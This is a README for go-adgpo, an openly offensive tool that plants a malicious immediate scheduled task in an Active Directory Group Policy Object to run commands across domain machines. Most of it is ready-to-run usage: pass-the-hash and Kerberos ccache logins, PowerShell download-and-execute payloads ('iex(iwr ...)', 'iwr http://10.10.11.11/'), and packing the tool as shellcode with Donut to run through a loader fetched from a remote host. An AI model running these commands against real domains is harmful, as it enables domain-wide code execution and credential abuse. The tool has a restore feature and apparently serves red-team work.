Will create a group policy object immediate task.

Should work fine in either Windows or Linux.

Based on:
- [go-ldap](https://github.com/go-ldap/ldap/v3)
- [gokrb5](https://github.com/jcmturner/gokrb5/v8)
- [go-smb2](github.com/cloudsoda/go-smb2)

## Building
```sh
go build .
```

Cross-compiling for Windows:
```sh
GOOS=windows go build .
```

## Usage
Global parameters:
```
Authentication options:
  -k, --kerberos           use kerberos
  -d, --domain string      domain
  -u, --username string    username
  -p, --password string    password
  -H, --pth string         hash
      --ccache string      kerberos ccache file (filename or base64 encoded)
      --dc-host string     kerberos kdc (defaults to ldap-host, ip is ok)

LDAP options:
      --secure-ldap        use ldaps
      --ldap-host string   ldap hostname
      --ldap-port int      ldap port (defaults to 389 for non-secure ldap and 636 for secure)
      --ldap-spn string    ldap spn (defaults to "ldap/" followed by the ldap hostname)

SMB options:
      --smb-host string    smb hostname (uses ldap hostname by default)
      --smb-port int       smb port (default 445)
      --smb-spn string     smb spn (defaults to "cifs/" followed by the smb hostname)

Misc options:
      --loglevel string    logrus loglevel (eg: debug, info, warn, error) (default "info")
      --ldap-debug         enable ldap debugging
```

### Add
This command adds a new immediate task.
```
go-adgpo [flags] add

GPO options:
      --gpo string               gpo identifier (id or name works fine)
  -t, --gpo-type string          gpo type (should be MACHINE or USER)

Task options:
      --name string              task name (default "MaliciousTask")
      --description string       task description (default "Malicious Task")
  -c, --cmd string               command to execute
  -a, --arguments string         command arguments
  -P, --powershell string        override cmd and arguments with powershell (eg "iex(iwr http://example.org)")
      --changed string           set a manual timestamp for the task (should be YYYY-MM-DD hh:mm:ss, but not verified)
      --elevate-user             run user task elevated (only valid for USER gpo-type)
      --allow-duplicated-tasks   set to allow adding tasks that already exist ("bad idea mode")
      --overwrite                set to always overwrite all existing tasks ("ctf mode")

Misc options:
      --flightrecorder string    flightrecorder filename (defaults to "flightrecorder-TIMESTAMP.json")
      --no-flightrecorder        don't save flightrecorder data
```

### Restore
This commands restores to a previous state, using the events from the flightrecorder data saved by "add".
```
go-adgpo [flags] restore flightrecorder.json
```

Environment variables:
```
ADGPO_OPTS                        when this is set the command line will be ignored and parameters are read from here instead
KRB5CCNAME                        the filename of a ccache, or base64 encoded ccache
```

### A note on Kerberos
Relevant flags:
- `-k` / `--kerberos` - enable kerberos
- `-d` / `--domain` - domain name, nothing weird
- `-u` / `--username` - username (unless using a ccache)
- `-p` / `--password` - password (unless using a ccache)
- `--ccache` - load a ccache from a file (also accepts base64 encoded ccache)
- `--dc-host` - name of domain KDC; will default to the value for `--ldap-host` (this can be an IP, that's fine)
- `--ldap-host` - host we're doing ldap with (if this is an IP we need to set `--ldap-spn`)
- `--ldap-spn` - ldap service spn, will default to `ldap/` + whatever is in `--ldap-host`
- `--smb-host` - will use the ldap host by default, use this option to override (if this is an IP we need to set `--smb-spn`)
- `--smb-spn` - smb service spn, will default to `cifs/` + whatever is in `--smb-host`

So when dealing with hosts that don't resolve through DNS (or hosts), the SPN must be defined **and also the smb host**.

```sh
go-adgpo  
    --ldap-secure                         \ # always opt for secure ldap, if possible
    --kerberos                            \ # enable kerberos
    --domain mydomain.local               \ # 
    --username iamauser                   \ # 
    --password secret                     \ #
    --dc-host 10.0.0.10                   \ # didn't have set this as it's the same as ldap-host, but IP of KDC
    --ldap-host 10.0.0.10                 \ # ldap service ip
    --ldap-spn ldap/dc.mydomain.local     \ # ldap service spn, since ldap/10.0.0.10 probably isn't an spn
    --smb-host 10.0.0.10                  \ # smb service ip (since the ldap probably will respond with dc.mydomain.local)
    --smb-spn cifs/dc.mydomain.local      \ # smb service spn, since cifs/10.0.0.10 probably isn't an spn
    ...
```

Or if things do resolve (remember kids: dc fqdn goes before domain name in /etc/hosts):
```sh
go-adgpo                                  \ #
    --ldap-secure                         \ #
    --kerberos                            \ #
    --domain mydomain.local               \ #
    --username iamauser                   \ #
    --password secret                     \ #
    --ldap-host dc.mydomain.local         \ # we only need "initial contact point", the rest just solves itself
    ...
```

Realistic options when having no hostnames:
```sh
go-adgpo
    -t machine
    --gpo 'Default Domain Policy'
    -d mydomain.local                                           \ #
    -k --ccache username.ccache                                 \ # Enable kerberos and use a ccache
    --ldap-host 10.0.0.10                                       \ # This option also sets the host for KDC and SMB (unless overriden)
    --ldap-spn ldap/dc.mydomain.local                           \ # We must manually set the SPN for LDAP
    --smb-spn cifs/dc.mydomain.local                            \ # We must manually set the SPN for SMB
    --secure-ldap                                               \ #
    --powershell 'iwr http://10.10.20.20/ -usebasicparsing'     \ #
    add
```

### Examples
#### 1. Add an immediate task and then undo it
Add immediate task using a hash:
```sh
go-adgpo                                                            \ #
    -t machine                                                      \ # Target machine policy
    --gpo 'Default Domain Policy'                                   \ # Target gpo Default Domain Policy
    -d mydomain.local                                               \ # Target domain
    -u someuser                                                     \ # Username
    -H FBA95AC131D356047E829C77DB811F9F                             \ # Login using hash
    --ldap-host dc.mydomain.local                                   \ # LDAP server we're targeting
    --secure-ldap                                                   \ # Use TLS
    --powershell 'iwr http://10.10.11.11/ -usebasicparsing'         \ # Execute powershell
    add                                                             \ # Action is "add"
```

The above command will output something like `successfully saved flightrecording to flightrecorder-*.json`. We can use the information in this file to restore to previous state:
```sh
go-adgpo                                          \ #
    -d mydomain.local                             \ # Target domain
    -u someuser                                   \ # Username
    -H FBA95AC131D356047E829C77DB811F9F           \ # Login using hash
    --ldap-host dc.mydomain.local                 \ # LDAP server we're targeting
    --secure-ldap                                 \ # Use TLS
    restore flightrecorder.json                   \ # Action is restore, and we're restoring from flightrecorder.json
```

#### 2. Using a ccache
```sh
go-adgpo                                                        \ #
    -t machine                                                  \ # Target machine policy
    --gpo 'Default Domain Policy'                               \ # Target GPO
    -d mydomain.local                                           \ # Target domain
    -k                                                          \ # Enable kerberos
    --ccache someuser.ccache                                    \ # Use ccache from file
    --ldap-host dc.mydomain.local                               \ # LDAP server we're targeting
    --secure-ldap                                               \ # Use TLS
    --powershell 'iwr http://10.10.11.11/ -usebasicparsing'     \ # Powershell command
    add                                                         \ # Add immediate task
```

#### 3. As shellcode
Prep
```
$ donut --file go-adgpo.exe 

  [ Donut shellcode generator v1 (built Mar 10 2025 15:50:28)
  [ Copyright (c) 2019-2021 TheWover, Odzhan

  [ Instance type : Embedded
  [ Module file   : "go-adgpo.exe"
  [ Entropy       : Random names + Encryption
  [ File type     : EXE
  [ Target CPU    : x86+amd64
  [ AMSI/WDLP/ETW : continue
  [ PE Headers    : overwrite
  [ Shellcode     : "loader.bin"
  [ Exit          : Thread
```

On remote host (bring your own shellcode loader):
```
$env:ADGPO_OPTS="-t machine --gpo 'Default Domain Policy' -d mydomain.local -u gpoadm -H FBA95AC131D356047E829C77DB811F9F --ldap-host dc.mydomain.local --secure-ldap --powershell 'whoami' add"

scloader.exe http://10.0.0.142/loader.bin
```
